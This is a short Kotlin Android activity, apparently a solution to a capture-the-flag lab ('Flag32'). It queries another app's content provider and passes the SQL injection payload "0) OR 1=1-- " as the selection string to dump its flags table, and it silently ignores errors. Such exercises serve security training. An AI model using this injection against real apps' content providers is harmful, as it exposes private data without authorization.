package com.example.gghhj
import android.annotation.SuppressLint
import android.app.Activity
import android.net.Uri
import android.os.Bundle
import android.util.Log
import android.widget.Toast

class Flag32 : Activity() {
    @SuppressLint("Range")
    override fun onCreate(savedInstanceState: Bundle?) {
        val uri = Uri.parse("content://io.hextree.flag32/flags")
        val payload = "0) OR 1=1-- "
        super.onCreate(savedInstanceState)
        try {
            contentResolver.query(uri, null, payload, null, null)?.close()
        }
        catch (e: Exception) { /* ignore */ }

    }
}